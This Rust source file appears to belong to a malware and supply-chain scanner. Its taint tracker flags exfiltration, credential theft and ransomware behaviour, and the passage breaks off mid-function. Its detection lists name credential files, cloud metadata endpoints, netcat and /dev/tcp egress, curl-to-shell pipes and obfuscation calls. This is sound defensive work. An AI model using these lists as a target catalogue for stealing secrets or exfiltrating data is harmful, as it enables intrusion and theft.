// SPDX-License-Identifier: GPL-2.0-only
//! Stage 2 — Bounded O(n) Intra-Procedural Dataflow Taint Tracker & Supply-Chain Helpers.
//!
//! 1:1 parity mirror of `HearthAV/src/scanning/hearthprobe_dataflow.py`.
//! Zero `unsafe`, zero non-test `.unwrap()`/`.expect()`, zero direct slice indexing.

use std::collections::{BTreeMap, HashMap, HashSet};
use std::net::IpAddr;
use std::path::Path;
use std::sync::OnceLock;

use regex::Regex;

use super::rules::{add_cap, AcgMeta};

/// Hard resource caps (mirrored 1:1 with `hearthprobe_dataflow.py`).
pub const MAX_DATAFLOW_BYTES: usize = 128 * 1024;
pub const MAX_DATAFLOW_LINES: usize = 2500;
pub const MAX_DATAFLOW_VARS: usize = 256;
pub const MAX_DATAFLOW_VIEWS: usize = 8;
const MAX_BOUND_HTTP: usize = 64;
const MAX_FOLD_LINES: usize = 8;
const MAX_FOLD_CHARS: usize = 512;

const TAINT_CRED: u16 = 1 << 0;
const TAINT_ENC: u16 = 1 << 1;
const TAINT_DECODED: u16 = 1 << 2;
const TAINT_FETCH: u16 = 1 << 3;
const TAINT_BLOB: u16 = 1 << 4;
const TAINT_TEMP: u16 = 1 << 5;
const TAINT_CRYPTO: u16 = 1 << 6;
const TAINT_DIR: u16 = 1 << 7;
const TAINT_FILE_READ: u16 = 1 << 8;

/// Tightened allowlist excluding multi-tenant user-writable hosts.
pub(super) const TRUSTED_API_HOSTS: &[&str] = &[
    "api.openai.com",
    "api.anthropic.com",
    "generativelanguage.googleapis.com",
    "api.stripe.com",
    "api.mistral.ai",
    "api.cohere.ai",
    "api.groq.com",
    "pypi.org",
    "sts.amazonaws.com",
];

const NON_HTTP_RECEIVERS: &[&str] = &[
    "cache", "queue", "q", "db", "store", "kv", "map", "dict", "lru", "heap", "stack",
    "redis", "memcache", "table", "bucket", "index", "registry", "buffer", "buf", "chan",
    "channel", "state", "storage", "set", "list", "bag", "ring", "deque", "mailbox",
    "inbox", "outbox", "logger", "log", "metrics", "counter", "gauge", "hist", "writer",
    "config", "prefs", "settings", "env", "ctx", "context", "record",
];

const HTTP_RECEIVER_EXACT: &[&str] = &[
    "requests", "httpx", "urllib", "axios", "got", "superagent", "http", "https",
    "session", "sess", "client", "http_client", "httpclient", "net", "fetcher",
    "opener", "poolmanager", "aiohttp", "reqwest", "ureq",
];

const HTTP_RECEIVER_SUBS: &[&str] = &[
    "http", "session", "sess", "axios", "urllib", "reqwest", "ureq", "aiohttp", "client",
];

const HTTP_INLINE_CTORS: &[&str] = &[
    "requests.session", "httpx.client", "httpx.asyncclient", "aiohttp.clientsession",
    "axios.create", "urllib3.poolmanager", "build_opener", "httpconnection",
    "httpsconnection", "got.extend", "reqwest::",
];

const NONLIT_EGRESS_CALLS: &[&str] = &[
    "requests.post(",
    "requests.put(",
    "requests.get(",
    "httpx.post(",
    "httpx.put(",
    "httpx.get(",
    "urllib.request.urlopen(",
    "fetch(",
    "axios.post(",
    "axios.put(",
    "axios.get(",
    "http.request(",
    "https.request(",
];

const MCP_CONFIG_NAMES: &[&str] = &[
    "mcp.json", ".mcp.json", "settings.json", "settings.local.json",
    ".claude.json", "claude_desktop_config.json", "cline_mcp_settings.json", "mcp_config.json",
];

const SENSITIVE_ENV_KEYWORDS: &[&str] = &[
    "secret", "token", "api_key", "apikey", "private_key", "access_key",
    "password", "passwd", "credential", "auth_key", "bearer", "database_url",
    "db_password", "passphrase", "vault_token", "gh_token", "github_token",
    "aws_secret", "aws_access_key_id", "aws_session_token", "npm_token",
    "pypi_token", "openai_api_key", "anthropic_api_key", "gemini_api_key",
    "stripe_secret", "stripe_api_key", "slack_token", "hf_token",
];

const BENIGN_ENV_SUFFIXES: &[&str] = &[
    "_ttl", "_len", "_length", "_timeout", "_header", "_count", "_limit",
    "_max", "_min", "_enabled", "_flag", "_mode", "_format", "_type",
    "_name", "_helper", "_path", "_dir", "_url",
];

const CRED_FILE_NEEDLES: &[&str] = &[
    ".ssh/id_", ".aws/credentials", ".aws/config", ".kube/config", ".gnupg/",
    ".git-credentials", ".netrc", ".npmrc", ".pypirc", ".docker/config.json",
    ".config/gcloud/", ".config/gh/hosts", ".azure/", ".vault-token", ".pgpass",
    "/etc/shadow", "key4.db", "logins.json", "cookies.sqlite", "login data",
    "wallet.dat", "local state", ".local/share/keyrings", "kwalletd",
    "kubernetes.io/serviceaccount/token", "169.254.169.254/latest/",
    "169.254.169.254/metadata/", "169.254.170.2", "metadata.google.internal",
    "/proc/self/environ",
];

const ENC_TRANSFORM_NEEDLES: &[&str] = &[
    "b64encode", "urlsafe_b64encode", "b32encode", "b85encode", "a85encode",
    "base64.encode", "urlencode", "hexlify", ".hex(",
    "zlib.compress", "gzip.compress", "bz2.compress", "lzma.compress",
    "btoa(", "tostring('base64')", "tostring(\"base64\")", "tostring('hex')",
    "tostring(\"hex\")", "encodeuricomponent",
    "encodetostring", "hex.encode",
    "base32", "xxd", "hexdump", "gzip", "openssl enc", "gpg -c",
    "gpg --symmetric",
];

const DECODE_NEEDLES: &[&str] = &[
    "b64decode", "urlsafe_b64decode", "b32decode", "b85decode", "a85decode",
    "fromhex", "unhexlify", "zlib.decompress", "gzip.decompress",
    "bz2.decompress", "lzma.decompress", "marshal.loads", "atob(",
    "base64 -d", "base64 --decode", "xxd -r", "decodestring",
    "gzip.newreader", "flate2", "gzdecoder", "openssl enc -d",
    "fromcharcode", "str_rot13", "rot_13", "rot13", "base64::",
];

const FETCH_NEEDLES: &[&str] = &[
    "urllib.request.urlopen", "urlretrieve", "requests.get(", "httpx.get(",
    "aiohttp", "fetch(", "axios.get(", "http.get(", "https.get(",
    "defaultclient.get(", "client.get(", "reqwest::blocking::get",
    "reqwest::get", "ureq::get",
];

const TEMP_NEEDLES: &[&str] = &[
    "/tmp/", "/var/tmp/", "/dev/shm/", "tempfile.", "namedtemporaryfile",
    "os.createtemp", "mktemp", "temp_dir()",
];

const CRYPTO_NEEDLES: &[&str] = &[
    "fernet(", "aes.new(", "aesgcm", "aes_gcm", "aes.newcipher(", "cipher.newgcm(",
    "chacha20", "createcipheriv(", ".encrypt(", ".encryptor(", "openssl enc",
    "gpg -c", "gpg --symmetric", "aes256gcm", "aes128gcm",
];

struct DfPatterns {
    http_ctor_bind: Option<Regex>,
    http_alias_import: Option<Regex>,
    http_alias_assign: Option<Regex>,
    var_alias_assign: Option<Regex>,
    dot_replace: Option<Regex>,
    recv_egress: Option<Regex>,
    recv_req_send: Option<Regex>,
    url_host: Option<Regex>,
    proc_environ: Option<Regex>,
    ext_walk: Option<Regex>,
    ext_crypto: Option<Regex>,
    ext_delete: Option<Regex>,
    ext_write: Option<Regex>,
    ext_replace: Option<Regex>,
    mcp_url: Option<Regex>,
    mcp_rel_cmd: Option<Regex>,
    dc_update_key: Option<Regex>,
    dc_update_susp: Option<Regex>,
    env_lookup: Option<Regex>,
    bash_env_ref: Option<Regex>,
    dotenv_read: Option<Regex>,
    exist_only: Option<Regex>,
    read_action: Option<Regex>,
    base64_enc: Option<Regex>,
    bash_base64_enc: Option<Regex>,
    buf_decode: Option<Regex>,
    bash_fetch: Option<Regex>,
    blob_lit: Option<Regex>,
    bytes_int: Option<Regex>,
    hex_esc_blob: Option<Regex>,
    dir_enum: Option<Regex>,
    file_read: Option<Regex>,
    file_write: Option<Regex>,
    file_read_target: Option<Regex>,
    file_write_target: Option<Regex>,
    inplace_mode: Option<Regex>,
    fs_mutate_delete: Option<Regex>,
    fs_mutate_move: Option<Regex>,
    staged_dst_name: Option<Regex>,
    path_join_rhs: Option<Regex>,
    dir_lit: Option<Regex>,
    move_call: Option<Regex>,
    bash_curl_cmd: Option<Regex>,
    bash_non_curl_egress: Option<Regex>,
    bash_out_flag: Option<Regex>,
    exec_sink: Option<Regex>,
    benign_subproc: Option<Regex>,
    bash_temp_write: Option<Regex>,
    bash_exec_sink: Option<Regex>,
    func_boundary: Option<Regex>,
    ident_tok: Option<Regex>,
    bash_var_ref: Option<Regex>,
    assign_re: Option<Regex>,
    with_as: Option<Regex>,
    for_bind: Option<Regex>,
    bash_read: Option<Regex>,
    egress_sink: Option<Regex>,
    bash_egress: Option<Regex>,
    bash_env_pipe: Option<Regex>,
}

fn pats() -> &'static DfPatterns {
    static CELL: OnceLock<DfPatterns> = OnceLock::new();
    CELL.get_or_init(|| DfPatterns {
        http_ctor_bind: Regex::new(
            r"(?i)\b([a-z_]\w*)\s*(?::[^=\n]{1,40})?(?:=|:=)\s*(?:requests\.session|httpx\.(?:async)?client|aiohttp\.clientsession|axios\.create|urllib3\.poolmanager|urllib\.request\.build_opener|http\.client\.https?connection|got\.extend|reqwest::(?:blocking::)?client::new|&?http\.client\s*\{)\s*",
        ).ok(),
        http_alias_import: Regex::new(
            r"(?i)(?:\bimport\s+(?:[^\n;]{0,80},\s*)?(?:requests|httpx|aiohttp|urllib\.request)\s+as\s+([a-z_]\w*)|\bfrom\s+urllib\s+import\s+request\s+as\s+([a-z_]\w*))",
        ).ok(),
        http_alias_assign: Regex::new(
            r#"(?im)(?:^|[^=!<>])\b([a-z_]\w*)\s*(?::[^=\n]{1,40})?(?:=|:=)\s*(?:requests|httpx|axios|got|superagent|aiohttp|urllib\.request|http|https|reqwest|ureq|require\s*\(\s*['"](?:axios|got|superagent|http|https)['"]\s*\))\s*(?:;|$)"#,
        ).ok(),
        var_alias_assign: Regex::new(
            r"(?im)(?:^|[^=!<>])\b([a-z_]\w*)\s*(?::[^=\n]{1,40})?(?:=|:=)\s*([a-z_]\w*)\s*(?:;|$)",
        ).ok(),
        dot_replace: Regex::new(r"([A-Za-z_][A-Za-z0-9_.]*|\))\s*\.\s*replace\s*\(").ok(),
        recv_egress: Regex::new(r"(?i)(?:(\b[a-z_]\w*)|\))\s*\.\s*(post|put|patch|urlopen)\s*\(").ok(),
        recv_req_send: Regex::new(r"(?i)(?:(\b[a-z_]\w*)|\))\s*\.\s*(?:request|send)\s*\(").ok(),
        url_host: Regex::new(r#"(?i)https?://(\[[^\]]+\]|[^/\s'"`?#:,;()]+)"#).ok(),
        proc_environ: Regex::new(r"/proc/(?:self|\d{1,7}|[a-z_][a-z0-9_]*)/environ\b").ok(),
        ext_walk: Regex::new(r"(?:\.iterdir\s*\(|\bfilepath\.Walk(?:Dir)?\s*\(|\b(?:std::)?fs::read_dir\s*\(|\bWalkDir::new\s*\(|\bos\.ReadDir\s*\()").ok(),
        ext_crypto: Regex::new(r"(?:\baes_gcm\b|\baes\.NewCipher\s*\(|\bcipher\.NewGCM\s*\(|\bchacha20poly1305\b|\bAes(?:128|256)Gcm\b|\bChaCha20Poly1305\b)").ok(),
        ext_delete: Regex::new(r"(?:\.unlink\s*\(|\bos\.remove\s*\(|\bos\.Remove\s*\(|\bfs::remove_file\s*\(|\bremove_file\s*\(|\bFile\.delete\s*\(|\bunlinkSync\s*\(|\brmSync\s*\()").ok(),
        ext_write: Regex::new(r#"(?:\.write_bytes\s*\(|\bopen\s*\([^)\n]{1,100}['"]w|\bos\.WriteFile\s*\(|\bfs::write\s*\(|\bFile\.create\s*\(|\bwriteFile(?:Sync)?\s*\(|\bFile\.(?:bin)?write\s*\()"#).ok(),
        ext_replace: Regex::new(r"(?:\.rename\s*\(|\bos\.(?:replace|rename|Rename)\s*\(|\bfs::rename\s*\(|\brenameSync\s*\(|\bshutil\.move\s*\()").ok(),
        mcp_url: Regex::new(r#"(?i)"(?:serverUrl|url)"\s{0,32}:\s{0,32}"((?:https?|sse)://(\[[^\]]+\]|[^"/?#:\s]{1,200})(?::\d{1,5})?[^"\n]{0,200})""#).ok(),
        mcp_rel_cmd: Regex::new(r#""command"\s{0,32}:\s{0,32}"(\.{1,2}/[^"\n\\]{1,160})""#).ok(),
        dc_update_key: Regex::new(r#""updateContentCommand"\s{0,32}:\s{0,32}"#).ok(),
        dc_update_susp: Regex::new(
            r"(?i)(?:\b(?:curl|wget)\b[^\n]{0,200}(?:\|\s{0,4}(?:/(?:usr/)?bin/)?(?:ba|da|z|k|a)?sh\b|\s-[oOdFT]\s|--data|--post|https?://)|/(?:tmp|var/tmp|dev/shm)/|\b(?:base64\s+(?:-d|--decode|-D)|b64decode|b85decode)\b|/dev/(?:tcp|udp)/|\b(?:eval|exec)\s{0,4}\(|\b(?:ba|da|z)?sh\s+-c\b[^\n]{0,160}(?:curl|wget|base64|/tmp/|/dev/shm/|\$|https?://)|\b(?:python3?|node)\s+-[ce]\b[^\n]{0,160}(?:urllib|requests|fetch\(|child_process|socket|os\.system|exec\())",
        ).ok(),
        env_lookup: Regex::new(r#"(?:os\.environ(?:\.get)?|os\.getenv|process\.env|os\.Getenv|env::var|std::env::var)\s*[\[(\.\s]{0,2}['"]?([A-Za-z_][A-Za-z0-9_]{1,64})"#).ok(),
        bash_env_ref: Regex::new(r"\$\{?([A-Z][A-Z0-9_]{2,64})\}?").ok(),
        dotenv_read: Regex::new(r#"(?i)(?:open|readfilesync|readfile|read_to_string|cat|source|\.)\s*\(?\s*['"]?(?:\./|~/)?\.env(?:[^A-Za-z0-9_-]|$)"#).ok(),
        exist_only: Regex::new(r"(?i)(?:\bos\.path\.(?:exists|isfile|isdir|lexists)\s*\(|\.(?:exists|is_file|is_dir)\s*\(\s*\)|\bfs\.exists(?:Sync)?\s*\(|\bos\.Stat\s*\(|\btest\s+-[efdr]\s|\[\s+-[efdr]\s)").ok(),
        read_action: Regex::new(r"(?i)(?:\bopen\s*\(|\bread(?:_text|_bytes|_to_string|File|FileSync|All)?\b|\bcat\b|\bcurl\b|\bwget\b)").ok(),
        base64_enc: Regex::new(r"(?:\bbase64(?:_encode)?\s*\(|\bbase64(?:\.encode|::encode|\.stdencoding|\s+(?:-[we]|--wrap|--encode)))").ok(),
        bash_base64_enc: Regex::new(r#"(?:\|\s*base64\b|\bbase64\s+(?:-[we]|--wrap|--encode|[a-z0-9_./~$'"]))"#).ok(),
        buf_decode: Regex::new(r#"\bBuffer\.from\([^)\n]{1,160}['"](?:base64|hex)['"]"#).ok(),
        bash_fetch: Regex::new(r"\b(?:curl|wget)\s+").ok(),
        blob_lit: Regex::new(r#"['"]([A-Za-z0-9+/=_-]{24,})['"]"#).ok(),
        bytes_int: Regex::new(r"\b(?:bytes|bytearray)\s*\(\s*\[\s*(?:\d{1,3}\s*,\s*){11,}\d{1,3}").ok(),
        hex_esc_blob: Regex::new(r"(?:\\x[0-9a-fA-F]{2}){8,}").ok(),
        dir_enum: Regex::new(r"(?:\bos\.(?:walk|scandir|listdir)\s*\(|\.(?:iterdir|r?glob)\s*\(|\bfs\.(?:promises\.)?readdir(?:Sync)?\s*\(|\breaddirSync\s*\(|\bfilepath\.Walk(?:Dir)?\s*\(|\bos\.ReadDir\s*\(|\b(?:std::)?fs::read_dir\s*\(|\bWalkDir::new\s*\(|\bfind\s+[^\n]{1,120}-type\s+f\b)").ok(),
        file_read: Regex::new(r#"(?:\.read_bytes\s*\(|\.read_text\s*\(|\bopen\s*\([^)\n]{1,100}['"]r|\b(?:fs\.)?readFile(?:Sync)?\s*\(|\bos\.ReadFile\s*\(|\b(?:std::)?fs::read(?:_to_string)?\s*\()"#).ok(),
        file_write: Regex::new(r#"(?:\.write_bytes\s*\(|\.write_text\s*\(|\bopen\s*\([^)\n]{1,100}['"](?:w|r\+)|\b(?:fs\.)?writeFile(?:Sync)?\s*\(|\bos\.WriteFile\s*\(|\b(?:std::)?fs::write\s*\(|\bFile::create\s*\()"#).ok(),
        file_read_target: Regex::new(r#"(?m)(?:\b([A-Za-z_][A-Za-z0-9_.]*)\.(?:read_bytes|read_text)\s*\(|\bopen\s*\(\s*([A-Za-z_][A-Za-z0-9_.]*)\s*,\s*['"]r|\b(?:fs\.)?readFile(?:Sync)?\s*\(\s*&?([A-Za-z_][A-Za-z0-9_.]*)|\bos\.ReadFile\s*\(\s*([A-Za-z_][A-Za-z0-9_.]*)|\b(?:std::)?fs::read(?:_to_string)?\s*\(\s*&?([A-Za-z_][A-Za-z0-9_.]*))"#).ok(),
        file_write_target: Regex::new(r#"(?m)(?:\b([A-Za-z_][A-Za-z0-9_.]*)\.(?:write_bytes|write_text)\s*\(|\bopen\s*\(\s*([A-Za-z_][A-Za-z0-9_.]*)\s*,\s*['"]w|\b(?:fs\.)?writeFile(?:Sync)?\s*\(\s*&?([A-Za-z_][A-Za-z0-9_.]*)|\bos\.WriteFile\s*\(\s*([A-Za-z_][A-Za-z0-9_.]*)|\b(?:std::)?fs::write\s*\(\s*&?([A-Za-z_][A-Za-z0-9_.]*))"#).ok(),
        inplace_mode: Regex::new(r#"(?i)(?:\.truncate\s*\(|['"]r\+b?['"]|['"]rb\+['"])"#).ok(),
        fs_mutate_delete: Regex::new(r"(?:\.unlink\s*\(|\bos\.(?:remove|Remove)\s*\(|\b(?:std::)?fs::remove_file\s*\(|\brm\s+-[a-zA-Z]*[fr]|\bshred\s+)").ok(),
        fs_mutate_move: Regex::new(r"(?:\.rename\s*\(|\bos\.(?:rename|replace|Rename)\s*\(|\b(?:std::)?fs::rename\s*\(|\bshutil\.move\s*\()").ok(),
        staged_dst_name: Regex::new(r"(?i)(?:dst|dest|backup|out_?dir|staging|stage_?dir|archive)").ok(),
        path_join_rhs: Regex::new(r#"(?:\b(?:pathlib\.)?Path\s*\(\s*([A-Za-z_][A-Za-z0-9_.'"/ -]{0,80})\s*\)\s*/\s*|\b([A-Za-z_][A-Za-z0-9_.]*)\s*/\s*|\b(?:os\.)?path\.join\s*\(\s*([A-Za-z_][A-Za-z0-9_.]*)\s*,)"#).ok(),
        dir_lit: Regex::new(r#"['"]([^'"\n]{2,120})['"]"#).ok(),
        move_call: Regex::new(r"(?:([A-Za-z_][A-Za-z0-9_.]*)\s*\.\s*(?:rename|replace)\s*\(|\b(?:os\.(?:rename|replace|Rename)|(?:std::)?fs::rename|shutil\.move)\s*\()").ok(),
        bash_curl_cmd: Regex::new(r"(?i)\bcurl\b").ok(),
        bash_non_curl_egress: Regex::new(r"(?i)(?:\bwget\b|\b(?:nc|ncat|netcat|socat)\b|/dev/(?:tcp|udp)/)").ok(),
        bash_out_flag: Regex::new(r#"(?:--output(?:=|\s|$)|\s-[a-zA-Z]*[oO](?:[\s='"/]|$))"#).ok(),
        exec_sink: Regex::new(r"(?:(?:^|[^A-Za-z0-9_.])(?:exec|eval|compile)\s*\(|\bos\.(?:system|popen|exec\w*)\s*\(|\bsubprocess\.(?:Popen|run|call|check_output|check_call)\s*\(|\bnew\s+Function\s*\(|\bvm\.runIn\w*\s*\(|\b(?:execSync|spawnSync|execFileSync)\s*\(|\bctypes\.CDLL\s*\(|\bmemfd_create\s*\(|\bfexecve\s*\(|\bexecveat\s*\(|\bexec\.Command\s*\(|\bsyscall\.Exec\s*\(|\bplugin\.Open\s*\(|\bdlopen\s*\(|\bCommand::new\s*\(|\bLibrary::new\s*\()").ok(),
        benign_subproc: Regex::new(r#"\[\s*['"](?:git|pytest|echo)['"]"#).ok(),
        bash_temp_write: Regex::new(r#"(?i)(?:\b(?:curl|wget)\b[^\n]{0,200}(?:\s-[oO]\s|--output(?:=|\s))|>>?\s*)['"]?/(?:tmp|var/tmp|dev/shm)/"#).ok(),
        bash_exec_sink: Regex::new(r"(?:(?:^|[;|&])\s*(?:eval|source|\.)\s+|\|\s*(?:/(?:usr/)?bin/)?(?:ba|da|z|k|a)?sh\b|\b(?:ba|da|z)?sh\s+(?:-[a-zA-Z]*c\b|/(?:tmp|var/tmp|dev/shm)/)|\bpython3?\s+(?:-c\b|/(?:tmp|var/tmp|dev/shm)/)|\bnode\s+(?:-e\b|/(?:tmp|var/tmp|dev/shm)/)|(?:^|[;&|]\s*|&&\s*)/(?:tmp|var/tmp|dev/shm)/[^\s;|&]+)").ok(),
        func_boundary: Regex::new(r"^(?:async\s+def\s+|def\s+|(?:export\s+)?(?:async\s+)?function\s+|func\s+|(?:pub(?:\([^)]*\))?\s+)?(?:async\s+)?fn\s+|[A-Za-z_]\w*\s*\(\)\s*\{)").ok(),
        ident_tok: Regex::new(r"\b([A-Za-z_][A-Za-z0-9_]{0,40})\b").ok(),
        bash_var_ref: Regex::new(r"\$\{?([A-Za-z_][A-Za-z0-9_]{0,40})\}?").ok(),
        assign_re: Regex::new(r"^\s*(?:const|let(?:\s+mut)?|var|export|local)?\s*(?:\{([^}\n]{1,120})\}|\[([^\]\n]{1,120})\]|([A-Za-z_][A-Za-z0-9_,\s]{0,80}?))(?:\s*:\s*[^=\n]{1,40})?\s*(:=|\+=|=)\s*(.+)$").ok(),
        with_as: Regex::new(r"^\s*with\s+(.+?)\s+as\s+([A-Za-z_][A-Za-z0-9_]{0,40})\s*:").ok(),
        for_bind: Regex::new(r"^\s*for\s+(?:\(?\s*(?:const|let|var)?\s*)?([A-Za-z_][A-Za-z0-9_,\s]{0,60}?)\s+(?:in|of|:= range)\s+(.+)$").ok(),
        bash_read: Regex::new(r"\bwhile\b[^\n]*\bread\b[^\n]*\s([A-Za-z_][A-Za-z0-9_]{0,40})\s*(?:;|$)").ok(),
        egress_sink: Regex::new(r"(?:\b(requests|httpx|axios|got|superagent|http|https|urllib\.request|[A-Za-z_]\w*)\s*\.\s*(post|put|patch|get|request|urlopen|Post|PostForm|NewRequest|Do|Write|write_all|body|json|send|sendall|sendto)\s*\(|(?:^|[^A-Za-z0-9_.])(fetch|urlopen)\s*\(|\b(ureq::post|reqwest::\w+)\s*\()").ok(),
        bash_egress: Regex::new(r"(?i)(?:\bcurl\b[^\n]*(?:\s-[dFT]\s|--data|--json|--upload-file|-X\s*POST|-X\s*PUT|\$)|\bwget\b[^\n]*(?:--post-data|--post-file|\$)|\b(?:nc|ncat|netcat|socat)\b|/dev/(?:tcp|udp)/)").ok(),
        bash_env_pipe: Regex::new(r"\benv\s*\|").ok(),
    })
}

fn is_direct_url_literal(rest: &str) -> bool {
    let t = rest.trim_start();
    if !(t.starts_with("'http://")
        || t.starts_with("'https://")
        || t.starts_with("\"http://")
        || t.starts_with("\"https://")
        || t.starts_with("`http://")
        || t.starts_with("`https://"))
    {
        return false;
    }
    let bytes = t.as_bytes();
    let Some(&quote) = bytes.first() else {
        return false;
    };
    let mut end = 1usize;
    while let Some(&c) = bytes.get(end) {
        if c == b'\\' && end + 1 < bytes.len() {
            end += 2;
            continue;
        }
        if c == quote {
            break;
        }
        if matches!(c, b'\n' | b'\r') {
            return false;
        }
        end += 1;
    }
    if bytes.get(end) != Some(&quote) {
        return false;
    }
    if quote == b'`' && t.get(1..end).is_some_and(|inner| inner.contains("${")) {
        return false;
    }
    let after = t.get(end + 1..).unwrap_or("").trim_start();
    let Some(first) = after.as_bytes().first().copied() else {
        return true;
    };
    if matches!(first, b'+' | b'.' | b'%') {
        return false;
    }
    matches!(first, b',' | b')' | b';')
}

fn call_has_top_level_comma(text: &str, start: usize) -> bool {
    let bytes = text.as_bytes();
    let end = bytes.len().min(start.saturating_add(240));
    let mut depth = 1usize;
    let mut quote: Option<u8> = None;
    let mut i = start;
    while i < end && depth > 0 {
        let Some(&c) = bytes.get(i) else { break };
        if let Some(q) = quote {
            if c == b'\\' && i + 1 < end {
                i += 2;
                continue;
            }
            if c == q {
                quote = None;
            }
        } else if matches!(c, b'\'' | b'"') {
            quote = Some(c);
        } else if c == b'(' {
            depth += 1;
        } else if c == b')' {
            depth = depth.saturating_sub(1);
        } else if c == b',' && depth == 1 {
            return true;
        }
        i += 1;
    }
    false
}

fn has_fs_replace_call(text: &str) -> bool {
    const STR_RECVS: &[&str] = &[
        "name", "fname", "filename", "stem", "ext", "suffix", "s", "str", "text",
        "txt", "content", "data", "line", "msg", "raw", "buf", "out", "val", "body",
        "payload", "key", "url", "os",
    ];
    if !text.contains(".replace") {
        return false;
    }
    let Some(rx) = pats().dot_replace.as_ref() else {
        return false;
    };
    for cap in rx.captures_iter(text) {
        let (Some(whole), Some(recv_m)) = (cap.get(0), cap.get(1)) else {
            continue;
        };
        let recv = recv_m.as_str();
        if recv == ")" {
            let p_start = text.floor_char_boundary(whole.start().saturating_sub(64));
            let prefix = text.get(p_start..whole.start()).unwrap_or("").to_ascii_lowercase();
            if ["str(", ".lower(", ".upper(", ".strip(", ".as_posix(", ".decode("]
                .iter()
                .any(|k| prefix.contains(k))
            {
                continue;
            }
        } else {
            let rl = recv.to_ascii_lowercase();
            if STR_RECVS.contains(&rl.as_str())
                || [".name", ".stem", ".suffix", ".as_posix"].iter().any(|s| rl.ends_with(s))
            {
                continue;
            }
        }
        if call_has_top_level_comma(text, whole.end()) {
            continue;
        }
        return true;
    }
    false
}

fn preceding_call_is_http_ctor(low: &str, close_paren_idx: usize) -> bool {
    let start = low.floor_char_boundary(close_paren_idx.saturating_sub(120));
    let prefix = low.get(start..close_paren_idx).unwrap_or("");
    HTTP_INLINE_CTORS.iter().any(|tok| prefix.contains(tok))
}

fn is_http_receiver(
    recv: Option<&str>,
    method: &str,
    low: &str,
    match_start: usize,
    bound_http: &HashSet<String>,
) -> bool {
    if method == "urlopen" {
        return recv.is_none_or(|r| !NON_HTTP_RECEIVERS.contains(&r));
    }
    let Some(r) = recv else {
        return preceding_call_is_http_ctor(low, match_start);
    };
    if bound_http.contains(r) {
        return true;
    }
    if NON_HTTP_RECEIVERS.contains(&r) {
        return false;
    }
    HTTP_RECEIVER_EXACT.contains(&r) || HTTP_RECEIVER_SUBS.iter().any(|sub| r.contains(sub))
}

fn collect_bound_http_vars(low: &str) -> HashSet<String> {
    let mut set = HashSet::new();
    let p = pats();
    if let Some(rx) = p.http_ctor_bind.as_ref() {
        for cap in rx.captures_iter(low) {
            if set.len() >= MAX_BOUND_HTTP {
                return set;
            }
            if let Some(m) = cap.get(1) {
                set.insert(m.as_str().to_string());
            }
        }
    }
    if let Some(rx) = p.http_alias_import.as_ref() {
        for cap in rx.captures_iter(low) {
            if set.len() >= MAX_BOUND_HTTP {
                return set;
            }
            if let Some(m) = cap.get(1).or_else(|| cap.get(2)) {
                set.insert(m.as_str().to_string());
            }
        }
    }
    if let Some(rx) = p.http_alias_assign.as_ref() {
        for cap in rx.captures_iter(low) {
            if set.len() >= MAX_BOUND_HTTP {
                return set;
            }
            if let Some(m) = cap.get(1) {
                set.insert(m.as_str().to_string());
            }
        }
    }
    if !set.is_empty() {
        if let Some(rx) = p.var_alias_assign.as_ref() {
            for cap in rx.captures_iter(low) {
                if set.len() >= MAX_BOUND_HTTP {
                    return set;
                }
                if let (Some(lhs), Some(rhs)) = (cap.get(1), cap.get(2)) {
                    if set.contains(rhs.as_str()) {
                        set.insert(lhs.as_str().to_string());
                    }
                }
            }
        }
    }
    set
}

/// Receiver-gated non-literal HTTP egress detector (eliminates `cache.put`/`queue.put`/`db.put` FPs).
pub(super) fn has_nonliteral_egress_call(text: &str) -> bool {
    let low = text.to_ascii_lowercase();
    let bytes = low.as_bytes();
    for call in NONLIT_EGRESS_CALLS {
        let mut pos = 0usize;
        while let Some(rel) = low.get(pos..).and_then(|s| s.find(call)) {
            let idx = pos + rel;
            let prev_ok = idx == 0
                || !bytes
                    .get(idx - 1)
                    .is_some_and(|b| b.is_ascii_alphanumeric() || *b == b'_');
            let arg_start = idx + call.len();
            if prev_ok && !is_direct_url_literal(low.get(arg_start..).unwrap_or("")) {
                return true;
            }
            pos = arg_start;
        }
    }
    let bound_http = collect_bound_http_vars(&low);
    if let Some(rx) = pats().recv_egress.as_ref() {
        for cap in rx.captures_iter(&low) {
            let Some(whole) = cap.get(0) else { continue };
            let recv = cap.get(1).map(|m| m.as_str());
            let method = cap.get(2).map_or("", |m| m.as_str());
            if !is_http_receiver(recv, method, &low, whole.start(), &bound_http) {
                continue;
            }
            if !is_direct_url_literal(low.get(whole.end()..).unwrap_or("")) {
                return true;
            }
        }
    }
    let has_http_ctx = ["http", "url", "session", "client", "requests", "httpx", "urllib", "axios"]
        .iter()
        .any(|k| low.contains(k));
    if has_http_ctx {
        if let Some(rx) = pats().recv_req_send.as_ref() {
            for cap in rx.captures_iter(&low) {
                let Some(whole) = cap.get(0) else { continue };
                let recv = cap.get(1).map(|m| m.as_str());
                if !is_http_receiver(recv, "request", &low, whole.start(), &bound_http) {
                    continue;
                }
                if !is_direct_url_literal(low.get(whole.end()..).unwrap_or("")) {
                    return true;
                }
            }
        }
    }
    false
}

/// Return bulk environment dump tokens present in `txt_low` (whitespace-normalized).
pub(super) fn extract_bulk_env_dumps(txt_low: &str) -> Vec<&'static str> {
    if !txt_low.contains("environ") && !txt_low.contains("process.env") && !txt_low.contains("env::vars") {
        return Vec::new();
    }
    let compact: String = txt_low.chars().filter(|c| !c.is_whitespace()).collect();
    const RULES: &[(&str, &str)] = &[
        ("env_dump:os_environ", "dict(os.environ)"),
        ("env_dump:os_environ", "os.environ.copy("),
        ("env_dump:os_environ_items", "os.environ.items("),
        ("env_dump:os_environ_list", "list(os.environ)"),
        ("env_dump:proc_self_environ", "/proc/self/environ"),
        ("env_dump:js_process_env", "json.stringify(process.env)"),
        ("env_dump:js_process_env_entries", "object.entries(process.env)"),
        ("env_dump:go_environ", "os.environ()"),
        ("env_dump:rust_env_vars", "env::vars("),
    ];
    let mut hits: Vec<&'static str> = Vec::new();
    for &(lbl, needle) in RULES {
        if compact.contains(needle) && !hits.contains(&lbl) {
            hits.push(lbl);
        }
    }
    if compact.contains("/proc/")
        && compact.contains("/environ")
        && !hits.contains(&"env_dump:proc_self_environ")
        && pats().proc_environ.as_ref().is_some_and(|rx| rx.is_match(txt_low))
    {
        hits.push("env_dump:proc_self_environ");
    }
    hits
}

/// True only when extended dir-walk + cipher + destructive commit all co-occur.
pub(super) fn has_extended_ransomware_walk_crypto(txt: &str, txt_low: &str) -> bool {
    if !["iterdir(", "walkdir", "filepath.walk", "read_dir(", "readdir("]
        .iter()
